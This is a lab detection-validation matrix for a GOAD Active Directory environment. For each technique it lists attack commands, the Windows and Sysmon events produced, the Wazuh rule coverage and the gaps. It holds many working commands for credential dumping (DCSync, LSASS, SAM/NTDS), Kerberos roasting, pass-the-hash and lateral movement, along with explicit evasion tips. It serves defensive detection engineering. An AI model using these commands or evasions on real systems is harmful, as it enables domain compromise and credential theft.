# ATTACK → TELEMETRY → WAZUH DETECTION MATRIX
### GOAD / sevenkingdoms.local detection validation
**Built:** 2026-12-02 · **Targets:** kingslanding (.10), winterfell (.11), castelblack (.22) · **Attacker:** 192.168.56.3

---

## 0. AUTHORIZATION AND SCOPE

This matrix is for the lab described above, which is operated by the document owner for
detection engineering. Every command below is intended to be run **only** against those
three hosts. The purpose is to measure Wazuh's coverage, not to provide operational
tooling for any other environment.

---

## 1. MEASURED TELEMETRY BASELINE

Everything in the "Verdict" columns later depends on this. These are measured facts from
the estate, not assumptions.

### 1.1 Sysmon — event IDs that actually ship

Confirmed present in the Wazuh archive across current + rotated files:

```
EID  1 process create ....... SHIPS    EID 12 reg create/delete ... SHIPS
EID  2 file time changed .... SHIPS    EID 13 reg set value ....... SHIPS
EID  3 network connect ...... SHIPS    EID 15 FileCreateStreamHash  SHIPS (19)
EID  5 process terminated ... SHIPS    EID 17 pipe created ........ SHIPS
EID  6 driver loaded ........ SHIPS (102)  EID 18 pipe connected ... SHIPS
EID  7 image loaded ......... SHIPS    EID 19 WMI filter ......... SHIPS (26)
EID  8 CreateRemoteThread ... SHIPS (76)   EID 20 WMI consumer ... SHIPS (5)
EID  9 RawAccessRead ........ SHIPS    EID 21 WMI consumer→filter SHIPS (6)
EID 10 process access ....... SHIPS    EID 22 DNS query ........... SHIPS
EID 11 file create .......... SHIPS    EID 23 file delete ......... SHIPS
```

**Sysmon is fully engaged** — including EID 8, 15, and the WMI trio, which are the ones
usually missing. That materially changes several verdicts below.

### 1.2 Windows audit policy — measured

| Subcategory | Setting | Consequence |
|---|---|---|
| Logon / Special Logon | **Success and Failure** | 4624, 4625, 4648, 4672 covered |
| Process Creation | **Success and Failure** | 4688 |
| Directory Service Access | **Success and Failure** | 4662 — DCSync visible |
| Directory Service Changes | **Success and Failure** | 5136, 5137 |
| Directory Service Replication | **Success and Failure** | 4662 replication GUIDs |
| Account Management (all) | **Success and Failure** | 4720/4724/4728/4732/4741 |
| Kerberos Authentication Service | **Success and Failure** | 4768, 4771 |
| Kerberos Service Ticket Ops | **Success and Failure** | 4769, 4770 |
| Audit Policy Change | **Success and Failure** | 4719 |
| Authentication Policy Change | Success only | — |
| **Handle Manipulation** | **No Auditing** | **4756/sensitive-handle opens invisible** |
| **SAM** | **No Auditing** | SAM-object access not logged |
| **Sensitive Privilege Use** | **No Auditing** | no 4673/4674 baseline |
| Other Logon/Logoff | **No Auditing** | no 4649/4778/4779 |

### 1.3 PowerShell logging — measured

| Control | State |
|---|---|
| **ScriptBlockLogging (4104)** | **ON** — 3,623 events shipped |
| ModuleLogging (4103) | **OFF** — only 7 stray events |
| Transcription | **OFF** |
| 4688 command line | shipping (330 events); cmdline capture not independently confirmed |

### 1.4 Custom rule inventory

**170 rules** in `100100–100399` across `/var/ossec/etc/rules/local_rules_*.xml`.
Baseline coverage otherwise comes from the stock Wazuh ruleset (60000-series for Windows
security, 92000-series for Sysmon).

### 1.5 Verdict legend

| Tag | Meaning |
|---|---|
| **[M-DET]** | Measured DETECTED in our own campaign — rule ID and event cited |
| **[M-GAP]** | Measured NOT DETECTED in our campaign |
| **[RULE]** | A rule exists per the inventory; not exercised in our campaign |
| **[NO-RULE]** | Verified no matching custom rule exists; stock may or may not fire |

---

## 2. RECONNAISSANCE

### 2.1 nmap stealth / OS detection
```bash
sudo nmap -sS -sV -O -Pn --top-ports 100 192.168.56.10 192.168.56.11 192.168.56.22
sudo nmap -sS -T2 -f --data-length 24 -D RND:10 192.168.56.10   # fragmented + decoy
```
**Windows side:** no host log for a SYN scan. A completed TCP handshake gives **Sysmon EID 3** (network connect) only if the DC initiates. Listening-port scans leave **nothing**.
**Wazuh:** only `100230` (possible port scan) if the scan is *outbound from a monitored host*, chained from `100229`. Inbound scans from Kali are **invisible**.
**Evasion:** `-sS` never completes a handshake — nothing to log. `-T2` keeps under any rate heuristic.
**Gap:** no network-layer sensor. Wazuh is host-based; an inbound scan of the DC is undetectable by design.

### 2.2 SMB null session / enumeration
```bash
crackmapexec smb 192.168.56.10 -u '' -p '' --shares
crackmapexec smb 192.168.56.10 -u vagrant -p vagrant --shares --users --groups --sessions
enum4linux-ng -A 192.168.56.10
```
**Windows side:** **5140** (share accessed) + **5145** (detailed file share) on share access; **4624 type 3** (network logon). Null sessions are normally refused on modern DCs → **4625**.
**Wazuh:** `100131` (sensitive share accessed, lvl 8) — **[RULE]**, but **measured dead**: `100131` fired **zero** times across the entire campaign despite real SYSVOL access. Treat as non-functional.
**Evasion:** authenticated enumeration blends with admin baseline.
**Gap:** `100131` is the only share-access rule and it does not fire. 5140/5145 arrive but have no custom rule.

### 2.3 LDAP anonymous bind / expensive search
```bash
ldapsearch -x -H ldap://192.168.56.10 -b "DC=sevenkingdoms,DC=local" -s base
ldapsearch -x -H ldap://192.168.56.10 -b "DC=sevenkingdoms,DC=local" "(objectClass=*)" "*" +   # expensive
```
**Windows side:** **EID 1644** (expensive/inefficient LDAP search), **EID 2889** (unsigned bind). Both **confirmed shipping** — 12,085 and 109 events.
**Wazuh:** `100353` lvl 8 (per-1644) — **[M-DET]**, fired 15,329× in the campaign window. `100354` lvl 13 (flood, 20/300s) — **[M-DET]** but fires 52/h on *benign* traffic, so it is not a usable flood indicator. `100350` (unsigned bind, lvl 6) — **[RULE]**.
**Evasion:** paged results (`-E pr=100/noprompt`) reduce per-query cost below the 1644 threshold.
**Gap:** `100353` is pure noise (**987 alerts/hour with no attacker present**, 78% of all DC custom-alert volume). This is the single largest detection-quality defect in the estate.

### 2.4 BloodHound / SharpHound
```bash
bloodhound-python -u vagrant -p vagrant -d sevenkingdoms.local -ns 192.168.56.10 -c All --zip
# Windows collector (through a session):
SharpHound.exe -c All --outputdirectory C:\Temp --zipfilename bh.zip -t 2
```
**Windows side:** the LDAP storm produces **1644 ×N** → `100353` **[M-DET]** and `100354` **[M-DET]**. `SharpHound.exe` process creation → **Sysmon EID 1** + **4688**; file drop → **Sysmon EID 11**.
**Wazuh:** collection is caught only via the LDAP noise. The `SharpHound.exe` binary itself has **no dedicated rule** (`100234` "known offensive tooling executed" exists — **[RULE]**, but it keys on a hardcoded image list that does **not** include SharpHound).
**Evasion:** `-c DCOnly` (LDAP only, no SMB) is quiet; `--Stealth` uses slow collection. Doing it **through a reverse SSH tunnel** so the source is `127.0.0.1` defeats any source-based logic.
**Gap:** no rule anchors on the SharpHound artifact names (`*_users.json`, `*_computers.json`, `*_groups.json`) written to disk.

### 2.5 kerbrute user enumeration
```bash
kerbrute userenum -d sevenkingdoms.local --dc 192.168.56.10 /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt
```
**Windows side:** **EID 4768** with `status 0x6` (client not found) or **4771** `0x6` for each bad principal.
**Wazuh:** `100341` lvl 3 (AS-REQ for non-existent principal) `[RULE]`, **measured — did not fire** in our run. `100340` lvl 10 (username enumeration, 2/600s chained from 100341) **[M-GAP]**: fired 8× but **zero** in the enumeration window during our campaign; the real detection came from nothing.
**Evasion:** use a **real** username list first so failures return `0x18` (pre-auth failed) rather than `0x6`; slower than 2-per-600s keeps `100340` dormant.
**Gap:** `100340` counts `100341` matches, but `100341` is level 3 and only logs on `0x6`. Any attacker enumerating with a plausible list produces `4771 0x18` instead — untracked.

### 2.6 DNS zone transfer
```bash
dig AXFR sevenkingdoms.local @192.168.56.10
dnsrecon -d sevenkingdoms.local -t axfr -n 192.168.56.10
```
**Windows side:** DNS Server log **EID 6004** (zone transfer) if DNS auditing on; otherwise **nothing**.
**Wazuh:** **no rule.** `[NO-RULE]`
**Evasion:** AXFR is usually *refused* on a DC (`Transfer failed.`), which also logs nothing.
**Gap:** complete blind spot — no DNS-server telemetry is collected (`Microsoft-Windows-DNS-Server-Service` is not in the agent's channel list).

### 2.7 SNMP enumeration
```bash
snmpwalk -v1 -c public 192.168.56.10
onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt 192.168.56.10
```
**Windows side:** SNMP service log only, and only if the SNMP feature is installed. **It is not installed on these DCs.**
**Wazuh:** **no rule.** `[NO-RULE]`
**Gap:** not applicable — port 161 is closed. Enumeration simply fails.

### 2.8 RPC endpoint / SID enumeration
```bash
rpcdump.py sevenkingdoms.local/vagrant:vagrant@192.168.56.10
lookupsid.py sevenkingdoms.local/vagrant:vagrant@192.168.56.10
rpcclient -U 'vagrant%vagrant' 192.168.56.10 -c 'enumdomusers; enumdomgroups'
```
**Windows side:** **4624 type 3**, and **4625 ×N** when `lookupsid` walks the RID range with invalid SIDs.
**Wazuh:** `100374` lvl 13 (sustained spray, 10 fails/hour) came from here — **[M-DET]** in our run, but only 6 alerts for 7 failures. `100372` lvl 6 (NTLM validation for non-existent account) fired once — **[M-DET]**.
**Evasion:** valid credentials + `enumdomusers` produces **no failures at all** — only a single 4624.
**Gap:** RID cycling with valid creds is silent.

### 2.9 Web application fingerprinting
```bash
whatweb -a 3 https://192.168.56.50:443          # Wazuh dashboard
curl -sk -I https://192.168.56.50:443
nikto -h https://192.168.56.50:443 -ssl
```
**Windows side:** none — this hits the Linux Wazuh dashboard, not a DC.
**Note:** the dashboard **is** the DA-adjacent target here; it holds administrative
access to the SIEM itself. Not covered by any rule. Set a strong password for it —
see `ENGAGEMENT-DOCUMENTATION.md` §1.2.1.
**Gap:** the SIEM's own web surface is unmonitored.

---

## 3. CREDENTIAL ACCESS

### 3.1 Kerberoasting (RC4 + AES)
```bash
impacket-GetUserSPNs sevenkingdoms.local/vagrant:vagrant -dc-ip 192.168.56.10 -request -outputfile spn.txt
impacket-GetUserSPNs sevenkingdoms.local/vagrant:vagrant -dc-ip 192.168.56.10 -request-user svc_backup -outputfile one.txt
Rubeus.exe kerberoast /rc4opsec /outfile:C:\Temp\k.txt      # RC4 only
Rubeus.exe kerberoast /aes /outfile:C:\Temp\k2.txt          # AES roasted
```
**Windows side:** **4769** with `ticketEncryptionType 0x17` (RC4) or `0x12` (AES), `serviceName != krbtgt`, from a single source.
**Wazuh:** `100101` lvl 13 "Kerberoasting: RC4 service ticket requested" — **[M-GAP]**. **Measured: never fired on either archive day.** `100104` lvl 10 fired twice on Administrator tickets — different signal. `100344` lvl 12 (AES ST for krbtgt) fired 7×.
**Evasion:** **AES roasting** (`/aes`) never produces `0x17`, so `100101` cannot match. This was the actual gap in our campaign.
**Gap:** the only kerberoast rule keys exclusively on RC4. AES-only roasting is completely blind. **Highest-value fix in this document.**

### 3.2 AS-REP roasting
```bash
impacket-GetNPUsers sevenkingdoms.local/ -dc-ip 192.168.56.10 -usersfile users.txt -no-pass -format hashcat
Rubeus.exe asreproast /format:hashcat /outfile:C:\Temp\a.txt
```
Requires a target with `DONT_REQUIRE_PREAUTH` set:
```powershell
Set-ADAccountControl -Identity svc_asrep -DoesNotRequirePreAuth $true
```
**Windows side:** **4768** with `preAuthType 0`.
**Wazuh:** `100103` lvl 12 — **[M-DET]**. Fired in our campaign at `2026-11-25T00:52:12.952Z` on `svc_asrep`, `_id 1795567932.19647701`.
**Evasion:** none meaningful — the 4768 field is authoritative.
**Gap:** none, when a roastable account exists. Detected cleanly.

### 3.3 Password spraying
```bash
# slow (safe — 1 attempt/user, spaced)
kerbrute passwordspray -d sevenkingdoms.local --dc 192.168.56.10 users.txt 'Summer2026!'
# fast
crackmapexec smb 192.168.56.10 -u users.txt -p 'Summer2026!' --continue-on-success
```
**Windows side:** **4625** (`0xC000006A` bad password) or **4771**; **4740** on lockout (threshold here is **5 / 5 min**).
**Wazuh:** `100374` lvl 13 — **[M-DET]** (6 alerts). `100105` lvl 10 (4/120s from 60122) `[RULE]`. `100371` lvl 5, `100372` lvl 6.
**Evasion:** **1 password per 5 minutes per account** stays under 100374's 10-per-hour. Kerberos spraying (`kerbrute`) generates 4771, which `100374` does **not** count — it counts NTLM/60122.
**Gap:** 100374 tracks only one auth path. Kerberos-only spraying is measured as 4771 with no custom rule.

### 3.4 Local admin brute force
```bash
crackmapexec smb 192.168.56.10 -u Administrator -p /usr/share/wordlists/rockyou.txt
hydra -l vagrant -P pass.txt smb://192.168.56.10
```
**Windows side:** **4625 ×N** then **4740**, and **4648** on success.
**Wazuh:** `100374` at 10/hour. Below that: **nothing**.
**Evasion:** the 5-attempt lockout means brute force is self-defeating here; credential *stuffing* at 4 attempts per window is not.
**Gap:** no rule for a burst of 4625 from a **single** source IP.

### 3.5 DCSync — impacket
```bash
impacket-secretsdump sevenkingdoms.local/vagrant:vagrant@192.168.56.10 -just-dc-ntlm
impacket-secretsdump -just-dc-user krbtgt sevenkingdoms.local/Administrator:'8dCT-<REDACTED>'@192.168.56.10
```
**Windows side:** **4662** with the three replication GUIDs:
`1131f6aa-9c07-11d1-f79f-00c04fc2dcd2` (DS-Replication-Get-Changes),
`1131f6ad-...` (Get-Changes-All), `89e95b76-...` (Get-Changes-In-Filtered-Set).
**Wazuh:** `100102` lvl **14** — **[M-DET]**, 57 alerts in ~2 seconds. This is the strongest custom rule in the estate. `100301` lvl 15 (ACL on naming context) also fired.
**Evasion:** run from a **DC local session** so `subjectUserName` is a machine account (`$`), or use DRSUAPI directly from a compromised DC.
**Gap:** if the DCSync is performed by an account that already has replication rights legitimately, no rule distinguishes it.

### 3.6 DCSync — mimikatz
```powershell
mimikatz.exe "lsadump::dcsync /domain:sevenkingdoms.local /user:krbtgt" "exit"
Invoke-Mimikatz -Command '"lsadump::dcsync /user:krbtgt"'
```
**Windows side:** same **4662** replication GUIDs. `mimikatz.exe` process create → **Sysmon EID 1**.
**Wazuh:** `100102` — **[M-DET]** (same path as 3.5). `100234` (known offensive tooling) `[RULE]` if mimikatz.exe name present.
**Evasion:** reflectively load mimikatz in memory (`Invoke-Mimikatz`) → no EID 1 for `mimikatz.exe`; **4662 still fires**.
**Gap:** naming only. The 4662 detection holds.

### 3.7 LSASS dump — procdump
```powershell
procdump64.exe -accepteula -ma lsass.exe C:\Temp\lsass.dmp
```
**Windows side:** **Sysmon EID 10** (`GrantedAccess 0x1fffff` or `0x1010`, `TargetImage lsass.exe`); **Sysmon EID 11** for the `.dmp`; **4688** for procdump.
**Wazuh:** `100197` lvl **16** "CRITICAL: LSASS memory access by $(sourceImage)" — **[M-DET]**, 898 alerts in the campaign. But it also fires **1,008 times on benign Defender/svchost activity** (measured), so 100197 is heavily polluted.
**Evasion:** `-mm` (minidump) with a custom `Savedump.exe` name; or read via `MiniDumpWriteDump` from a signed binary.
**Gap:** 100197 has no source allowlist — it flags Defender's own scans. Its precision is poor; it is currently the 5th-largest FP source.

### 3.8 LSASS dump — comsvcs.dll (LOLBin)
```powershell
$p = (Get-Process lsass).Id
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump $p C:\Temp\l.dmp full
```
**Windows side:** **Sysmon EID 10** on lsass; **Sysmon EID 1** `rundll32.exe` with `comsvcs.dll, MiniDump` in the command line; **EID 11** for the dump.
**Wazuh:** `100197` — **[M-DET]** via EID 10. `100191` lvl 12 (signed-binary proxy exec, mshta/regsvr32/rundll32) `[RULE]`, **measured firing** in campaign.
**Evasion:** copy `comsvcs.dll` to a temp path and rename → breaks the image-name signature, but **EID 10 still fires**.
**Gap:** the command line of `rundll32` is the real tell; `100191` matches image not arguments.

### 3.9 LSASS dump — Task Manager (GUI)
Manual: Task Manager → Details → lsass.exe → Create dump file.
**Windows side:** **Sysmon EID 10** from `taskmgr.exe`; **EID 11** `lsass.DMP` in `%TEMP%`.
**Wazuh:** `100197` — **[M-DET]**.
**Evasion:** relies on a human at the console; Wazuh still sees the EID 10.
**Gap:** none if EID 10 is collected.

### 3.10 LSASS dump — nanodump / handlekatz
```bash
# nanodump
nanodump.exe --write C:\Temp\n.dmp
nanodump.exe --ssp            # PPL bypass via SSP
# handlekatz
handlekatz.exe -o C:\Temp\hk.dmp
```
**Windows side:** **deliberately avoids** `GrantedAccess 0x1fffff`. nanodump uses a *handle* duplication path with minimal rights; handlekatz uses cloned handles. **Sysmon EID 10 still logs the open**, but with a low `GrantedAccess` (e.g. `0x1000` / `0x1400`).
**Wazuh:** `100197` matches **any** LSASS access and fired on all of it during our campaign — **[M-DET]**, but for the wrong reason (it also fires on Defender). It does not distinguish access masks.
**Evasion:** low-`GrantedAccess` dumps do not trip rules keyed on `0x1010`/`0x1fffff`. Since `100197` has no mask filter it happens to still fire — **accidentally**.
**Gap:** no rule on *cloned handle* patterns, no PPL-bypass detection (`--ssp` writes to a security package path — **no rule**).

### 3.11 SAM/SECURITY/SYSTEM hive dump
```powershell
reg save HKLM\SAM C:\Temp\sam.hiv
reg save HKLM\SYSTEM C:\Temp\sys.hiv
reg save HKLM\SECURITY C:\Temp\sec.hiv
```
```bash
impacket-secretsdump -sam sam.hiv -system sys.hiv -security sec.hiv LOCAL
```
**Windows side:** **Sysmon EID 1** `reg.exe` with `save`; **EID 11** for `.hiv` files. **4663** only if SAM auditing were on — **it is NOT** (measured).
**Wazuh:** `100199` lvl 13 "SAM/SECURITY hive dump attempt" — **[RULE]**, and it **fired 7× in our campaign** where `reg save` was used, so treat as **[M-DET]**.
**Evasion:** copy the hives via VSS (`copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SAM`) — no `reg.exe`, **no `100199`**.
**Gap:** SAM auditing off means 4663 never fires. VSS-based hive copy is invisible to custom rules.

### 3.12 NTDS.dit extraction
```powershell
ntdsutil "ac i ntds" "ifm" "create full C:\Temp\ntds" q q
```
```powershell
vssadmin create shadow /for=C:
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\NTDS\ntds.dit C:\Temp\ntds.dit
```
**Windows side:** **4688** `ntdsutil.exe` / `vssadmin.exe`; **Sysmon EID 1** with `create shadow`; **EID 11** for the copy. Shadow creation → **Sysmon EID 1** only (no dedicated shadow EID).
**Wazuh:** `100198` lvl 16 "NTDS.dit extraction attempt" — **[RULE]**. `100215` lvl 13 (mass file deletion/disk wipe) is unrelated. `100310` lvl 10 (access to NTDS or hive file) — **[RULE]**.
**Evasion:** `ntdsutil ifm` writes to a **temp dir** and produces a legitimate-looking `Active Directory\ntds.dit`; or use `diskshadow` script mode (less signatured than `vssadmin`).
**Gap:** no rule on `diskshadow.exe`. `100198` keys on `ntdsutil`/`vssadmin` image names.

### 3.13 Browser credential harvesting
```bash
# SharpChrome / lazagne
SharpChrome.exe logins
lazagne.exe all
```
**Windows side:** **Sysmon EID 1**, and **EID 11** access to `Login Data` (SQLite) under `%LOCALAPPDATA%\Google\Chrome\User Data\Default\`.
**Wazuh:** **no custom rule.** `[NO-RULE]`
**Evasion:** the browser DB is unencrypted for logins (DPAPI-wrapped key) — reading it produces only a file read.
**Gap:** no rule on `Login Data` / `Cookies` / `Web Data` file access. Complete blind spot.

### 3.14 Credential harvest from memory (sekurlsa)
```powershell
mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "exit"
```
**Windows side:** **Sysmon EID 10** on lsass (high `GrantedAccess`); **EID 1** for mimikatz.
**Wazuh:** `100197` — **[M-DET]**; `100110` lvl 13 (possible cred access against LSASS) — **[M-DET]**, 55 alerts.
**Evasion:** reflective load → no EID 1; **EID 10 remains**.
**Gap:** none for EID 10 path.

### 3.15 Clipboard / keylogging
```powershell
# clipboard
Get-Clipboard | Out-File C:\Temp\clip.txt
# keylogger (PowerShell)
Add-Type -AssemblyName System.Windows.Forms; ...  # or Get-Keystrokes (PowerSploit)
```
**Windows side:** PowerShell keylogger → **4104** script block (logging is **ON**). Clipboard → nothing intrinsic.
**Wazuh:** `100206` lvl 7 (clipboard or screen capture activity) — **[RULE]**. `100189` lvl 9 (script block with credential-theft keywords) `[RULE]`.
**Evasion:** native `Get-Clipboard` is a benign cmdlet; `100206` keys on specific strings.
**Gap:** keylogging via a **compiled** .NET assembly loaded reflectively produces no 4104 with keywords.

### 3.16 DPAPI master key abuse
```powershell
mimikatz.exe "dpapi::masterkey /in:%APPDATA%\Microsoft\Protect\<SID>\<GUID> /rpc" "exit"
SharpDPAPI.exe masterkeys /targets:...
```
**Windows side:** **Sysmon EID 1**; **EID 11** reads inside `%APPDATA%\Microsoft\Protect`.
**Wazuh:** **no custom rule.** `[NO-RULE]`
**Evasion:** DPAPI backup-key extraction over RPC (`/rpc`) uses the domain BK key — legitimate-looking DC call.
**Gap:** no rule on Protect-folder access or `dpapi::` patterns.

---

## 4. LATERAL MOVEMENT

### 4.1 Pass-the-Hash
```bash
impacket-psexec -hashes :<NThash> sevenkingdoms.local/Administrator@192.168.56.10
impacket-smbexec -hashes :<NThash> sevenkingdoms.local/Administrator@192.168.56.10
impacket-wmiexec -hashes :<NThash> sevenkingdoms.local/Administrator@192.168.56.10
crackmapexec smb 192.168.56.10 -u Administrator -H <NThash> -x whoami
```
**Windows side:** **4624 type 3** with `AuthenticationPackage NTLM` and **no** corresponding 4768/4769; **4672** if admin; **4648** sometimes.
**Wazuh:** `100147` lvl 8 (10/120s NTLM) and `100201` lvl 9 (6/120s, pass-the-hash burst) chained from `100161` **[RULE]**. `100184` lvl 9 (explicit credentials) — **[M-DET]**, but 1,343 alerts campaign-wide and **machine-account loopback noise dominates** (ai_verdict marks 455/464 as FP).
**Evasion:** a **single** PtH produces one 4624 — far below any threshold.
**Gap:** no rule for "NTLM logon with no preceding Kerberos for a privileged account". Single-shot PtH is silent.

### 4.2 Pass-the-Ticket
```bash
impacket-getTGT sevenkingdoms.local/vagrant:vagrant -dc-ip 192.168.56.10
export KRB5CCNAME=vagrant.ccache
impacket-psexec -k -no-pass sevenkingdoms.local/vagrant@kingslanding.sevenkingdoms.local
```
**Windows side:** **4624** with `AuthenticationPackage Kerberos`, and the **absence** of a fresh **4768** at that moment; **4769** for the service.
**Wazuh:** `100344` lvl 12 (AES ST for krbtgt) — **[RULE]**, fired 7×. `100304` lvl 12 (machine account TGT from `::1`) — **[M-DET]** (13 alerts).
**Evasion:** reuse a ticket while its lifetime is valid — indistinguishable from legitimate use without correlating 4768 timing.
**Gap:** no rule correlating "4624 Kerberos with no 4768 in the last N minutes".

### 4.3 Overpass-the-Hash / Pass-the-Key
```bash
impacket-getTGT sevenkingdoms.local/vagrant -hashes :<NThash> -dc-ip 192.168.56.10
Rubeus.exe asktgt /user:vagrant /rc4:<NThash> /ptt
```
**Windows side:** **4768** with `ticketEncryptionType 0x17` (RC4 requested when AES is expected) — the tell.
**Wazuh:** `100344` **[RULE]** only for krbtgt. No rule on **RC4-for-a-modern-account**.
**Evasion:** request AES (`/aes256:`) instead → no downgrade visible.
**Gap:** no "downgrade to RC4" rule, which is the canonical Overpass-the-Hash signal.

### 4.4 PsExec-style service install (EID 7045)
```bash
impacket-psexec sevenkingdoms.local/Administrator:'8dCT-<REDACTED>'@192.168.56.10
```
**Windows side:** **7045** (service installed) — **34 events ship**; **4697** (security log) — **19 ship**; **Sysmon EID 1** for `PSEXESVC.exe`; **EID 13** service registry write.
**Wazuh:** `100195` lvl 11 (service installed) — **[M-DET]**, fired in campaign. `100149` lvl 11 (new service, from 61138) `[RULE]`. `100203` lvl 13 (PsExec-style, PSEXESVC) **[RULE]** — did **not** fire in our run.
**Evasion:** rename the service binary (`-service-name Custom`), or use `sc create` with a benign name.
**Gap:** `100203` keys on the literal `PSEXESVC` name — trivially renamed.

### 4.5 WMI execution
```bash
impacket-wmiexec sevenkingdoms.local/Administrator:'8dCT-<REDACTED>'@192.168.56.10
```
```powershell
Invoke-WMIMethod -Class Win32_Process -Name Create -ArgumentList "calc.exe" -ComputerName kingslanding
```
**Windows side:** **4688** with `parentProcessName wmiprvse.exe`; **Sysmon EID 1** same parent; **EID 20/21** only for *permanent* subscriptions, not this.
**Wazuh:** `100190` lvl 10 (WMI remote process creation) — **[RULE]**. `100151` lvl 10 (LOLBin) — **[M-DET]** (38 alerts) but keys on `WMIC.exe` image, which impacket `wmiexec` does **not** use.
**Evasion:** impacket `wmiexec` calls WMI over DCOM — no `WMIC.exe` process on target, only `wmiprvse.exe` spawning.
**Gap:** no rule on `wmiprvse.exe` as parent. `100190` exists but was not exercised.

### 4.6 WinRM / Evil-WinRM
```bash
evil-winrm -i 192.168.56.10 -u Administrator -p '8dCT-<REDACTED>'
```
```powershell
Enter-PSSession -ComputerName kingslanding -Credential (Get-Credential)
```
**Windows side:** **4624 type 3**; **4103/4104** if PS logging; **Sysmon EID 1** for `wsmprovhost.exe` spawning children; **91** (WinRM operational).
**Wazuh:** `100202` lvl 9 (command via WinRM/PSRemoting) — **[RULE]**.
**Evasion:** WinRM is a legitimate admin protocol — blends with admin baseline entirely.
**Gap:** no rule on `wsmprovhost.exe` spawning a shell.

### 4.7 DCOM lateral movement
```bash
impacket-dcomexec sevenkingdoms.local/Administrator:'8dCT-<REDACTED>'@192.168.56.10
```
```powershell
$c = [activator]::CreateInstance([type]::GetTypeFromCLSID("9BA05972-F6A8-11CF-A442-00A0C90A8F39","kingslanding"))
$c.Document.Application.ShellExecute("cmd.exe","/c calc.exe","C:\Windows\System32",$null,0)
```
CLSIDs: MMC20 (`49B2791A-B1AE-4C90-9B8E-E860BA07F889`), ShellWindows (above), ShellBrowserWindow (`C08AFD90-F2A1-11D1-8455-00A0C91F3880`).
**Windows side:** **4688** with `parentProcessName explorer.exe` or `dllhost.exe`; **Sysmon EID 1** with **no parent-child telemetry for the DCOM call itself**; **EID 3** outbound to 135.
**Wazuh:** **no dedicated rule.** `[NO-RULE]`
**Evasion:** DCOM leaves no service, no task, no scheduled artifact — it is the quietest lateral path here.
**Gap:** complete blind spot for MMC20/ShellWindows/ShellBrowserWindow CLSIDs.

### 4.8 RDP / restricted admin (PtH over RDP)
```bash
xfreerdp /v:192.168.56.10 /u:Administrator /pth:<NThash> /cert-ignore
# enable restricted admin first (requires admin):
# reg add HKLM\System\CurrentControlSet\Control\Lsa /v DisableRestrictedAdmin /t REG_DWORD /d 0
```
**Windows side:** **4624 type 10** (RemoteInteractive); **1149** (RDP auth succeeded) in `Microsoft-Windows-TerminalServices-RemoteConnectionManager`; **Sysmon EID 3** to 3389.
**Wazuh:** `100183` lvl 7 (RDP logon by user from IP) — **[RULE]**. `100361`/`100360` appeared in our benign baseline.
**Evasion:** PtH over RDP with restricted admin produces 4624 type 10 with **NTLM** package and no 4648.
**Gap:** no rule distinguishing restricted-admin RDP (no credential delegation) from normal RDP.

### 4.9 SCM remote service creation
```bash
impacket-atexec sevenkingdoms.local/Administrator:'8dCT-<REDACTED>'@192.168.56.10 'whoami'
sc \\192.168.56.10 create evil binPath= "cmd /c calc.exe"
```
**Windows side:** **7045**, **4697**, **Sysmon EID 13** for `HKLM\SYSTEM\CurrentControlSet\Services\evil`.
**Wazuh:** `100195` — **[M-DET]**. `100194` lvl 11 (Run key) is registry-side but keyed to Run keys, not services.
**Evasion:** `atexec` uses a **task**, not a service — see 5.1.
**Gap:** none for services.

### 4.10 SSH to Windows
```bash
ssh vagrant@192.168.56.10
```
**Windows side:** **4624 type 5/3**; `OpenSSH/Operational` log; **Sysmon EID 1** for `sshd.exe` → `powershell.exe`.
**Wazuh:** `100231` is LLMNR, not SSH. **No rule.** `[NO-RULE]`
**Evasion:** SSH is native here (OpenSSH 9.5) and used legitimately — we used it ourselves.
**Gap:** no rule on `sshd.exe` spawning a shell on a DC.

### 4.11 SMB named pipe impersonation
```bash
impacket-smbexec sevenkingdoms.local/Administrator:'8dCT-<REDACTED>'@192.168.56.10
```
**Windows side:** **Sysmon EID 17/18** pipe created/connected; **4624 type 3**.
**Wazuh:** **no rule on pipes.** `[NO-RULE]`
**Evasion:** custom pipe name avoids any known-name list.
**Gap:** EID 17/18 ship (320 / 4,947 events) but **nothing consumes them**. High-value unused telemetry.

---

## 5. EXECUTION

### 5.1 Scheduled task
```bash
impacket-atexec sevenkingdoms.local/Administrator:'8dCT-<REDACTED>'@192.168.56.10 'whoami'
schtasks /create /tn "Updater" /tr "cmd /c calc.exe" /sc onlogon /ru SYSTEM
schtasks /create /tn "Hidden" /tr "cmd /c calc" /sc minute /mo 5 /f    # hidden variant
```
**Windows side:** **4698** (26 ship), **4702** (updated), **Sysmon EID 1** for `schtasks.exe`; task file in `C:\Windows\System32\Tasks\`.
**Wazuh:** `100192` lvl 10 (task created by subject) — **[M-DET]**, 13 alerts. `100193` lvl 9 (via schtasks) — **[M-DET]**, 17 alerts.
**Evasion:** create the task via **COM** (`Schedule.Service`) from PowerShell → no `schtasks.exe` process, but **4698 still fires**.
**Gap:** none on 4698. Hidden-task flag is not separately alerted.

### 5.2 Registry Run/RunOnce
```powershell
New-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "Up" -Value "C:\Temp\x.exe"
reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce /v Up /d C:\Temp\x.exe
```
**Windows side:** **Sysmon EID 13** (`TargetObject` = Run key), **EID 12** (create/delete).
**Wazuh:** `100194` lvl 11 (Run key modified) — **[M-DET]**, 16 alerts. `100196` lvl 13 (Winlogon/IFEO hijack) `[RULE]`.
**Evasion:** use `HKCU\...\Run` for a user who never logs in interactively → never executes, never alerts again.
**Gap:** none at write time.

### 5.3 Registry RunServices
```powershell
reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RunServices /v Up /d C:\Temp\x.exe
```
**Windows side:** **Sysmon EID 13**.
**Wazuh:** `100194` matches `Run` — whether it covers `RunServices` depends on the field regex. **[RULE]** (unverified for this key).
**Gap:** RunServices is legacy (NT4); on 2019 it does nothing, so it is a low-value test.

### 5.4 Startup folder
```powershell
copy C:\Temp\x.exe "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup\x.exe"
copy C:\Temp\x.exe "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp\x.exe"
```
**Windows side:** **Sysmon EID 11** (file create in Startup path).
